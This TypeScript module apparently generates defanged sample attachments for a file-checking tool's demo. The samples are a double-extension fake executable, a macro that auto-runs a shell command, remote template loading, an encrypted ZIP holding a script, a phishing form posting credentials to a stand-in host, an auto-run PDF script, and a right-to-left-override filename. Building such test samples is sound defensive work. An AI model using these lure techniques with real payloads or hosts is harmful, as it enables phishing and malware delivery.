/**
 * Harmless example files for "Try an example". Every one is built from synthetic bytes:
 * the "program" is just the letters MZ plus padding, the macro only shows a message box
 * and is never run, and the links point at reserved .example / .test domains.
 */
import { strToU8, zipSync, Zippable } from 'fflate';

export interface ExampleFile { name: string; bytes: Uint8Array; about: string }

const enc = (s: string) => strToU8(s);

/** MS-OVBA "compression" using only literal tokens: valid, and simple enough to build here. */
export function ovbaLiteral(src: string): Uint8Array {
  const data = enc(src);
  const out: number[] = [1];
  for (let off = 0; off < data.length; off += 3000) {
    const part = data.subarray(off, off + 3000);
    const body: number[] = [];
    for (let i = 0; i < part.length; i += 8) {
      body.push(0);
      for (let k = i; k < Math.min(i + 8, part.length); k++) body.push(part[k]);
    }
    const hdr = ((body.length + 2 - 3) & 0xfff) | (3 << 12) | 0x8000;
    out.push(hdr & 0xff, hdr >> 8, ...body);
  }
  return Uint8Array.from(out);
}

/** A tiny but valid Compound File holding one VBA module stream: enough to look like vbaProject.bin. */
export function fakeVbaProject(source: string): Uint8Array {
  const mod = ovbaLiteral(source);
  // Pad with a few unrelated bytes before the module like real projects (performance cache).
  const stream = new Uint8Array(Math.max(4096, 16 + mod.length));
  stream.set(mod, 16);
  const ss = 512;
  const dataSectors = Math.ceil(stream.length / ss);
  // Sectors: 0 = FAT, 1 = directory, 2.. = stream data.
  const total = 2 + dataSectors;
  const file = new Uint8Array(512 + total * ss);
  const dv = new DataView(file.buffer);
  [0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1].forEach((v, i) => file[i] = v);
  dv.setUint16(24, 0x3e, true); dv.setUint16(26, 3, true); dv.setUint16(28, 0xfffe, true);
  dv.setUint16(30, 9, true); dv.setUint16(32, 6, true);
  dv.setUint32(44, 1, true);          // FAT sectors
  dv.setUint32(48, 1, true);          // first directory sector
  dv.setUint32(56, 4096, true);       // mini stream cutoff: our stream is regular (we make it ≥ 4096)
  dv.setUint32(60, 0xfffffffe, true); dv.setUint32(68, 0xfffffffe, true);
  for (let i = 0; i < 109; i++) dv.setUint32(76 + i * 4, i === 0 ? 0 : 0xffffffff, true);
  const fat = 512;
  for (let i = 0; i < ss / 4; i++) dv.setUint32(fat + i * 4, 0xffffffff, true);
  dv.setUint32(fat, 0xfffffffd, true);        // FAT sector itself
  dv.setUint32(fat + 4, 0xfffffffe, true);    // directory: one sector
  for (let s = 0; s < dataSectors; s++) dv.setUint32(fat + (2 + s) * 4, s === dataSectors - 1 ? 0xfffffffe : 3 + s, true);
  const dir = 512 + ss;
  const entry = (i: number, name: string, type: number, child: number, start: number, size: number) => {
    const o = dir + i * 128;
    for (let k = 0; k < name.length; k++) dv.setUint16(o + k * 2, name.charCodeAt(k), true);
    dv.setUint16(o + 64, (name.length + 1) * 2, true);
    file[o + 66] = type; file[o + 67] = 1;
    dv.setUint32(o + 68, 0xffffffff, true); dv.setUint32(o + 72, 0xffffffff, true); dv.setUint32(o + 76, child, true);
    dv.setUint32(o + 116, start, true); dv.setUint32(o + 120, size, true);
  };
  entry(0, 'Root Entry', 5, 1, 0xfffffffe, 0);
  entry(1, 'VBA', 1, 2, 0, 0);
  entry(2, 'ThisDocument', 2, 0xffffffff, 2, stream.length);
  for (let i = 3; i < 4; i++) { dv.setUint32(dir + i * 128 + 68, 0xffffffff, true); dv.setUint32(dir + i * 128 + 72, 0xffffffff, true); dv.setUint32(dir + i * 128 + 76, 0xffffffff, true); }
  file.set(stream, 512 + 2 * ss);
  return file;
}

const CT = (main: string, extra = '') => `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/><Override PartName="/word/document.xml" ContentType="${main}"/>${extra}</Types>`;
const ROOT_RELS = `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>`;
const DOC = (body: string) => `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${body}<w:sectPr/></w:body></w:document>`;
const P = (t: string) => `<w:p><w:r><w:t xml:space="preserve">${t}</w:t></w:r></w:p>`;

export function exampleFiles(): ExampleFile[] {
  const files: ExampleFile[] = [];

  // 1. A "PDF invoice" that is really a program (MZ + padding; not runnable).
  const pe = new Uint8Array(2048);
  pe.set(enc('MZ'), 0);
  pe.set(enc('This program cannot be run in DOS mode.'), 78);
  files.push({ name: 'Invoice_2026_Dec.pdf.exe', bytes: pe, about: 'A program pretending to be a PDF' });

  // 2. A Word file with a macro that would run on opening.
  const macro = `Attribute VB_Name = "ThisDocument"\r\nSub Document_Open()\r\n  ' Example only: this text is never run.\r\n  MsgBox "Example macro"\r\n  Set s = CreateObject("WScript.Shell")\r\n  s.Run "powershell -c Write-Host example"\r\nEnd Sub\r\n`;
  const docm: Zippable = {
    '[Content_Types].xml': enc(CT('application/vnd.ms-word.document.macroEnabled.main+xml')),
    '_rels/.rels': enc(ROOT_RELS),
    'word/document.xml': enc(DOC(P('Please enable content to view your order confirmation.'))),
    'word/_rels/document.xml.rels': enc(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId9" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>`),
    'word/vbaProject.bin': fakeVbaProject(macro),
  };
  files.push({ name: 'Order_confirmation.docm', bytes: zipSync(docm), about: 'A Word file with a macro that runs on opening' });

  // 3. A Word file that loads a template from the internet.
  const remote: Zippable = {
    '[Content_Types].xml': enc(CT('application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml', '<Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>')),
    '_rels/.rels': enc(ROOT_RELS),
    'word/document.xml': enc(DOC(P('Rate card 2027'))),
    'word/_rels/document.xml.rels': enc(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/></Relationships>`),
    'word/settings.xml': enc(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>`),
    'word/_rels/settings.xml.rels': enc(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://templates.example/rate-card.dotm" TargetMode="External"/></Relationships>`),
  };
  files.push({ name: 'Rate_card_2027.docx', bytes: zipSync(remote), about: 'A Word file that loads something from the internet' });

  // 4. A password-protected ZIP holding a script (encrypted flag set; contents are placeholder bytes).
  const z = zipSync({ 'Statement_Dec.pdf.js': enc('// placeholder — not a real script'), 'readme.txt': enc('Password: 1234') }, { level: 0 });
  markEncrypted(z, 'Statement_Dec.pdf.js');
  files.push({ name: 'Statement.zip', bytes: z, about: 'A password-protected ZIP with a script inside' });

  // 5. An attached "sign-in" page.
  files.push({ name: 'Secure_Message.html', about: 'An attached page asking for a password', bytes: enc(`<!doctype html><html><head><title>Mailbox verification</title></head><body>
<h1>Your mailbox is almost full</h1><p>Sign in to keep receiving email.</p>
<form action="https://collect.example/login" method="post"><input name="email" type="email"><input name="pw" type="password"><button>Sign in</button></form>
<script>var x = atob('ZXhhbXBsZQ==');</script></body></html>`) });

  // 6. A PDF that runs JavaScript when opened.
  files.push({ name: 'Menu_NewYear.pdf', about: 'A PDF that runs code when opened', bytes: enc(`%PDF-1.4
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Annots [5 0 R] >> endobj
4 0 obj << /Type /Action /S /JavaScript /JS (app.alert\\('example'\\);) >> endobj
5 0 obj << /Type /Annot /Subtype /Link /Rect [0 0 100 20] /A << /S /URI /URI (https://menu.example/new-year) >> >> endobj
trailer << /Root 1 0 R >>
%%EOF`) });

  // 7. A normal picture (1×1 PNG).
  files.push({ name: 'photo.png', about: 'A normal picture', bytes: Uint8Array.from(atobBytes('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==')) });

  // 8. A name with a hidden right-to-left character: shows as "Price_list_exe.pdf".
  files.push({ name: 'Price_list_\u202Efdp.exe', bytes: pe.slice(), about: 'A name that hides its real ending' });
  return files;
}

function atobBytes(b64: string): number[] {
  const s = atob(b64);
  return [...s].map(c => c.charCodeAt(0));
}

/** Sets the "encrypted" bit for one entry in both the local and central headers. */
function markEncrypted(z: Uint8Array, name: string) {
  const n = enc(name);
  const match = (o: number) => n.every((v, i) => z[o + i] === v);
  for (let i = 0; i + 4 < z.length; i++) {
    if (z[i] !== 0x50 || z[i + 1] !== 0x4b) continue;
    if (z[i + 2] === 3 && z[i + 3] === 4 && match(i + 30)) z[i + 6] |= 1;
    if (z[i + 2] === 1 && z[i + 3] === 2 && match(i + 46)) z[i + 8] |= 1;
  }
}
